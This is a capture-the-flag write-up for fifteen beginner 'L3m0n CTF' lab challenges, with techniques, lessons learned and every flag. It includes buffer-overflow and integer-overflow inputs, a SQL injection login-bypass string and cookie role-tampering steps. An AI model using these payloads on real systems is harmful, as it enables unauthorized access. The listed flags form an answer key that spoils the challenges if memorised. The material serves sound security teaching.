# L3m0n CTF 2026 (Quals) — Chapter 0

**Author:** Prithak Das  
**Platform:** L3m0nCTF Beginner Labs  
**Chapter:** 0  
**Challenge count:** 15 (3 per category)  
**Points:** 50 TRP each, as shown in the challenge board screenshot  
**Categories:** Cryptography · Pwn · Web · Reverse Engineering · Digital Forensics

> This write-up is reconstructed from the challenge-solving conversation, terminal outputs, source snippets, and the user's challenge-board screenshot. Where exact challenge input text or a command transcript is no longer available, that gap is explicitly noted instead of inventing it.

---

## Challenge Board

| Category | Challenge | Points | Flag |
|---|---|---:|---|
| Cryptography | Secret Decoder Ring | 50 TRP | Confirmed in solve conversation |
| Cryptography | Layers of the Onion | 50 TRP | Confirmed in solve conversation |
| Cryptography | XOR Hero | 50 TRP | Confirmed in solve conversation |
| Pwn | Overflowing Ooze | 50 TRP | Flag reported from solve |
| Pwn | Magic Number | 50 TRP | Hosted output confirmed |
| Pwn | Candy Shop Overflow | 50 TRP | Hosted output confirmed |
| Web | Behind the Curtain | 50 TRP | Confirmed in solve conversation |
| Web | Cookie Monster's Jar | 50 TRP | Confirmed in solve conversation |
| Web | Villain's Login | 50 TRP | Confirmed in solve conversation |
| Reverse Engineering | Strings Attached | 50 TRP | User terminal output |
| Reverse Engineering | Snake Charmer | 50 TRP | Confirmed in solve conversation |
| Reverse Engineering | Gadget's Crackme | 50 TRP | Confirmed in solve conversation |
| Digital Forensics | Snapshot Secrets | 50 TRP | User-provided ExifTool output |
| Digital Forensics | Identity Crisis | 50 TRP | Confirmed in solve conversation |
| Digital Forensics | Wiretap Whiskers | 50 TRP | Confirmed in solve conversation |

---

# 1. Cryptography

## 1.1 Secret Decoder Ring

**Technique:** Caesar cipher  
**Key / shift:** 7 positions backwards

### Analysis and solution

The ciphertext used a Caesar substitution. Each alphabetic character was shifted by a fixed number of positions. Testing the Caesar shifts revealed that shifting the text **7 positions backwards** produced the readable result and the flag.

### Procedure

1. Identify the text as a Caesar-style substitution.
2. Test possible shifts or use a Caesar decoder.
3. Apply a shift of 7 backwards.
4. Read the decoded flag.

The exact ciphertext string and the specific decoder command are not retained in the available conversation context, so they are not recreated here.

### Flag

```text
L3m0n{3b56db3a159b883d2371437952be1635}
```

### Lesson learned

Caesar ciphers have a very small key space. A brute-force check of all 25 nontrivial shifts is usually sufficient to identify the plaintext.

---

## 1.2 Layers of the Onion

**Technique:** Multi-layer encoding  
**Decoding order:** Hexadecimal → Base64 → Base32

### Analysis and solution

The data was encoded multiple times. The solve required identifying and removing the layers in the correct order:

1. Decode the outer hexadecimal layer.
2. Decode the resulting Base64 data.
3. Decode the next Base32 layer.
4. Continue reading the output until the flag is revealed.

The exact encoded input and command transcript are not retained in the available conversation context.

### Flag

```text
L3m0n{022a9be46872055f0d6617b210e3aa88}
```

### Lesson learned

Encoding layers are not encryption. Recognizing common alphabets, padding, and output formats helps identify the next decoding operation.

---

## 1.3 XOR Hero

**Technique:** Single-byte XOR  
**Key:** `0x5a`

### Analysis and solution

The challenge used a single-byte XOR operation. The solution was to identify the repeating one-byte key and XOR the data with that byte to recover the plaintext.

### Procedure

1. Recognize the data as XOR-encoded.
2. Determine the single-byte key: `0x5a`.
3. XOR each byte with the key.
4. Interpret the recovered plaintext and extract the flag.

The original ciphertext and exact command/script are not retained in the current conversation context.

### Flag

```text
L3m0n{1cd8fe934260b44140ef396a04dfadb2}
```

### Lesson learned

XOR is reversible: applying the same key twice restores the original data. A single-byte XOR key can often be discovered through brute force or plaintext-pattern analysis.

---

# 2. Pwn

## 2.1 Overflowing Ooze

**Technique:** Buffer overflow / adjacent-variable overwrite

### Analysis

The challenge involved a small input buffer and an adjacent authorization-related variable. The local reproduction demonstrated that overflowing the buffer could alter the neighboring `is_admin` value.

### Local command used

```bash
python3 -c 'print("A"*16 + "B")' | ./ooze
```

### What the payload demonstrated

- The first 16 `A` characters filled the buffer.
- The following `B` byte (ASCII value 66) reached the adjacent variable.
- The local program showed `is_admin = 66` and reached the admin branch.

The local binary's flag file was not available. The challenge flag reported during the solve was:

### Flag

```text
L3m0n{99729af6855230fcd26e57976327d406}
```

### Lesson learned

A buffer overflow can affect data adjacent to the intended buffer, not only the return address. Understanding the layout of local variables is important when analyzing simple memory-corruption challenges.

---

## 2.2 Magic Number

**Technique:** Buffer overflow / structure-field overwrite

### Source logic reviewed

```c
struct {
    char spell[32];
    unsigned int secret;
} book;

book.secret = 0;
gets(book.spell);

if (book.secret == 0x6e306d33) {
    // print flag
}
```

The structure contains a 32-byte buffer followed by an unsigned integer. The unsafe `gets()` input does not enforce the buffer boundary.

### Target value

```text
0x6e306d33
```

The target value is stored little-endian. Its bytes are:

```text
33 6d 30 6e
```

These bytes correspond to ASCII:

```text
3m0n
```

### Payload and local command

The successful input was 32 `A` characters followed by `3m0n`.

```bash
python3 -c 'print("A"*32 + "3m0n")' | ./magic
```

### Hosted result

The hosted challenge confirmed the overwritten value as `0x6e306d33` and entered the success branch. The same overwrite was reproduced locally, but the local flag file was absent.

### Flag

```text
L3m0n{99211fb421de7faa767937a2451338ee}
```

### Lesson learned

Unsafe input can overwrite adjacent structure fields. Buffer size, structure layout, and endianness all matter when constructing a payload that targets a numeric field.

---

## 2.3 Candy Shop Overflow

**Technique:** Signed integer overflow / business-logic bypass

### Analysis

The Golden Flag Bar cost **1,000,000** coins. The program calculated the total using a signed 32-bit `int` and then checked whether the calculated total exceeded the wallet.

Relevant logic:

```c
int total = menu[choice - 1].price * qty;

if (total > wallet) {
    // insufficient funds
}

wallet -= total;

if (choice == 4) {
    // print flag
}
```

### Successful input

```text
Menu choice: 4
Quantity: 2148
```

### Calculation

```text
1,000,000 × 2,148 = 2,148,000,000
```

The mathematical product exceeds the maximum signed 32-bit integer, **2,147,483,647**. The challenge's 32-bit arithmetic wrapped the result to:

```text
-2,146,967,296
```

Because the program tested `total > wallet`, the negative total passed the affordability check. Subtracting a negative total increased the wallet.

The hosted lab showed the resulting wallet balance:

```text
2,146,967,396
```

### Flag

```text
L3m0n{ce9a10a23c2e29a7a001d321d177f668}
```

### Lesson learned

Validate quantity limits, use checked arithmetic or wider intermediate types, reject invalid negative totals, and never base payment or authorization decisions on an overflowed value.

---

# 3. Web

## 3.1 Behind the Curtain

**Technique:** Source inspection / hidden information discovery

### Analysis and solution

The flag was split into pieces hidden in different locations:

- A fragment was found in the HTML source.
- Another fragment was found in the linked CSS.
- The `robots.txt` file revealed a hidden vault path.
- The vault contained the final fragment.

### Steps

1. Inspect the page source and find the HTML fragment.
2. Inspect the linked CSS file and find another fragment.
3. Check `robots.txt`.
4. Follow the hidden vault path: `/secret-cartoon-vault/`.
5. Retrieve the final fragment and concatenate the pieces in order.

### Fragments recovered

HTML:

```text
L3m0n{654233b0b8a
```

CSS:

```text
740dec49e0f
```

Hidden vault:

```text
0eb3275ebe}
```

### Flag

```text
L3m0n{654233b0b8a740dec49e0f0eb3275ebe}
```

### Lesson learned

Sensitive information can be exposed through client-side source, stylesheets, and publicly accessible discovery files. Inspect the complete web content rather than only what is rendered visibly.

---

## 3.2 Cookie Monster's Jar

**Technique:** Cookie manipulation / Base64-encoded client-side role data

### Analysis

The application used a cookie named `jar_session`. Its contents were Base64-encoded JSON containing a role value. The role was initially `guest`.

### Steps

1. Inspect the browser cookies and locate `jar_session`.
2. Copy and Base64-decode its value.
3. Inspect the decoded JSON.
4. Change the role from `guest` to `admin`.
5. Encode the modified JSON back to Base64.
6. Replace the cookie value in the browser.
7. Refresh the page and access the admin state.

### Concept

Encoding is not a security control. If the application trusts a user-editable cookie to determine authorization, the user can modify that value. Role and privilege decisions should be enforced server-side and protected by integrity controls.

### Flag

```text
L3m0n{ea00ae29b665dcc28b7168e55291c133}
```

---

## 3.3 Villain's Login

**Technique:** SQL injection in authentication

### Payload used

```sql
' OR '1'='1' --
```

### Analysis and solution

The login input was vulnerable to SQL injection. The injected condition `'1'='1'` is always true. The comment marker `--` was used to comment out the remainder of the original SQL statement in the challenge's query context.

The payload was entered in the username field with an arbitrary password, allowing the vulnerable authentication logic to be bypassed.

### Flag

```text
L3m0n{6decfe706de49799146a988b599e476a}
```

### Lesson learned

Use parameterized queries and avoid concatenating untrusted input into SQL statements. Authentication logic must not depend on user-controlled query syntax.

---

# 4. Reverse Engineering

## 4.1 Strings Attached

**Technique:** Static inspection with the `strings` utility

### Commands used

```bash
file strings_attached
strings strings_attached | grep "L3m0n"
```

### Analysis

The first command identified the file as an ELF 64-bit binary. The second searched printable strings inside the executable for the challenge flag prefix.

### Output

```text
L3m0n{a659f74d32b844aa086c18b1ecc30a71}
```

### Lesson learned

Static inspection can reveal hard-coded strings and flags without executing a binary. Start with basic file identification and string extraction before moving to more complex reverse-engineering tools.

---

## 4.2 Snake Charmer

**Technique:** Reversing a custom string transformation

### Transformation logic

The challenge transformed input using three operations:

1. Reverse the string.
2. Add 3 to each character's ASCII value.
3. XOR each resulting value with `0x21`.

The solution reverses the operations in the opposite order:

1. XOR each value with `0x21`.
2. Subtract 3 from each value.
3. Reverse the resulting string.

### Conceptual reversal

```text
Encoded value
    ↓ XOR 0x21
    ↓ subtract 3 from each character
    ↓ reverse
Original plaintext
```

The challenge's transformation logic was analyzed and inverted to recover the expected value and flag.

### Flag

```text
L3m0n{2242060639c0e971ff0ffe2ad1917ff5}
```

### Lesson learned

When reversing a custom encoding, identify the operations and apply their inverses in reverse order. Reversal, arithmetic transformations, and XOR are individually reversible when their parameters are known.

---

## 4.3 Gadget's Crackme

**Technique:** Static analysis / XOR-obfuscated string

### Initial commands

```bash
file gadgets_crackme
strings gadgets_crackme
```

### Findings

The binary was identified as an ELF 64-bit x86-64 executable and was not stripped. The strings output exposed symbols such as `lock`, `check`, success/failure messages, and an encoded key.

Encoded key recovered from the binary:

```text
I6h5k~dg7161gg<d03c0d27`3<20`17ff6641fx
```

### Analysis

The first encoded character `I` and expected flag-prefix character `L` were used to derive the XOR key:

```text
'I' XOR 'L' = 0x05
```

The key was then applied to each character of the encoded string using single-byte XOR.

### Python decoding logic

```python
encoded = "I6h5k~dg7161gg<d03c0d27`3<20`17ff6641fx"
key = 0x05

decoded = ''.join(chr(ord(c) ^ key) for c in encoded)
print(decoded)
```

### Flag

```text
L3m0n{ab2434bb9a56f5a72e6975e42cc3314c}
```

### Lesson learned

Inspecting binary metadata and printable strings can reveal useful symbols and obfuscated data. A known plaintext prefix can help recover a simple XOR key.

---

# 5. Digital Forensics

## 5.1 Snapshot Secrets

**Technique:** Image metadata analysis

### Command used

```bash
exiftool postcard.jpg
```

### Analysis

The metadata output was inspected for unusual fields. The flag was found in the image's **User Comment** metadata field.

### Flag

```text
L3m0n{d4a8428dbfbbc956e0203a634f14644f}
```

### Lesson learned

Files can contain hidden information in metadata even when the visible content appears ordinary. Metadata tools should be part of the initial forensic workflow.

---

## 5.2 Identity Crisis

**Technique:** File-format validation / damaged PNG signature

### Analysis

The image was not recognized correctly because the PNG file signature had been damaged. The standard PNG signature is:

```text
89 50 4E 47 0D 0A 1A 0A
```

### Solution

1. Inspect the file's initial bytes.
2. Compare them with the expected PNG signature.
3. Restore the correct PNG signature bytes.
4. Reopen the repaired image and inspect the recovered content for the flag.

### Flag

```text
L3m0n{f11018bdfd3753a668238892d9fe236a}
```

### Lesson learned

File identification often relies on magic bytes rather than filenames or extensions. A small corruption in a header can prevent a file from opening even when the rest of the data remains intact.

---

## 5.3 Wiretap Whiskers

**Technique:** Packet capture analysis / plaintext HTTP inspection

### Analysis

The packet capture contained HTTP traffic. The investigation focused on identifying the login request and inspecting the request contents.

### Steps

1. Open the packet capture in a packet-analysis tool.
2. Identify the HTTP traffic.
3. Locate the login request.
4. Inspect the request method, path, and body.
5. The plaintext POST request to `/login` revealed the challenge information and flag.

The exact packet filter and full packet transcript are not retained in the available conversation context.

### Flag

```text
L3m0n{1708b56cb516b2c88abafc4d9b3b37e5}
```

### Lesson learned

Plaintext HTTP traffic can expose sensitive information in transit. Packet captures should be inspected for request paths, methods, headers, and bodies. Real applications should use HTTPS and avoid exposing credentials or sensitive values.

---

# Verified Flag Summary

## Cryptography

| Challenge | Flag |
|---|---|
| Secret Decoder Ring | `L3m0n{3b56db3a159b883d2371437952be1635}` |
| Layers of the Onion | `L3m0n{022a9be46872055f0d6617b210e3aa88}` |
| XOR Hero | `L3m0n{1cd8fe934260b44140ef396a04dfadb2}` |

## Pwn

| Challenge | Flag |
|---|---|
| Overflowing Ooze | `L3m0n{99729af6855230fcd26e57976327d406}` |
| Magic Number | `L3m0n{99211fb421de7faa767937a2451338ee}` |
| Candy Shop Overflow | `L3m0n{ce9a10a23c2e29a7a001d321d177f668}` |

## Web

| Challenge | Flag |
|---|---|
| Behind the Curtain | `L3m0n{654233b0b8a740dec49e0f0eb3275ebe}` |
| Cookie Monster's Jar | `L3m0n{ea00ae29b665dcc28b7168e55291c133}` |
| Villain's Login | `L3m0n{6decfe706de49799146a988b599e476a}` |

## Reverse Engineering

| Challenge | Flag |
|---|---|
| Strings Attached | `L3m0n{a659f74d32b844aa086c18b1ecc30a71}` |
| Snake Charmer | `L3m0n{2242060639c0e971ff0ffe2ad1917ff5}` |
| Gadget's Crackme | `L3m0n{ab2434bb9a56f5a72e6975e42cc3314c}` |

## Digital Forensics

| Challenge | Flag |
|---|---|
| Snapshot Secrets | `L3m0n{d4a8428dbfbbc956e0203a634f14644f}` |
| Identity Crisis | `L3m0n{f11018bdfd3753a668238892d9fe236a}` |
| Wiretap Whiskers | `L3m0n{1708b56cb516b2c88abafc4d9b3b37e5}` |

---

# Conclusion

Chapter 0 consisted of 15 beginner challenges, with three challenges in each of five categories. The collection covered classical ciphers and encoding, memory corruption and integer overflow, web source discovery and authentication flaws, static reverse engineering, and file/packet forensics.

The most important habit developed throughout the chapter was to inspect the evidence, understand the underlying mechanism, and verify the result rather than relying only on a challenge's visible description.

**All 15 challenges shown on the challenge board were marked solved.**
